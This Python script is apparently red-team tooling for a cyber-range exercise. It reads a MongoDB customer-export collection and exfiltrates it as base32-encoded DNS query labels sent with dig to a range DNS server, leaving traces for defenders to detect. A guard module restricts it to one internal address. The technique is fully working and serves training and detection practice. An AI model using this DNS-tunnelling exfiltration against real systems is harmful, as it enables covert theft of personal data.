#!/usr/bin/env python3
"""dns-metrics: the tier-5 exfiltration sender.

Reads the appdb.customers_export collection from the local mongo and ships it
out as a run of base32 DNS query labels to the range DNS box (10.0.10.5).
dnsmasq's query log is the evidence Blue reads; nothing is written to disk
and no other network traffic happens. Cron (or the Caldera "Paper Trail"
ability) runs it once per tick.
"""

import base64
import os
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)          # apply.sh copies guard.py next to this file
import guard

DNS = "10.0.10.5"                 # the range DNS box; the only allowed dest
ZONE = "exfil.range.internal"


def fetch_export():
    """The customers_export collection as one JSON string."""
    out = subprocess.run(
        ["mongosh", "--quiet", "--eval",
         "JSON.stringify(db.getSiblingDB('appdb').customers_export.find().toArray())"],
        capture_output=True, text=True, timeout=60)
    if out.returncode != 0:
        return None
    return out.stdout.strip()


def send(payload):
    """base32 the payload into <=52-char labels, one DNS query per label."""
    data = base64.b32encode(payload.encode())
    labels = [data[i:i + 52] for i in range(0, len(data), 52)]
    for n, label in enumerate(labels):
        guard.check(dest=DNS, dest_allow=[DNS], stop_flag=guard.STOP_FLAG)
        name = "%03d.%s.%s" % (n, label.decode(), ZONE)
        subprocess.run(["dig", "+short", "+time=2", "+tries=1", "@" + DNS, name],
                       capture_output=True, timeout=15)
        time.sleep(0.05)


def main():
    guard.check(dest=DNS, dest_allow=[DNS], stop_flag=guard.STOP_FLAG)
    payload = fetch_export()
    if payload:
        send(payload)
    return 0


if __name__ == "__main__":
    sys.exit(main())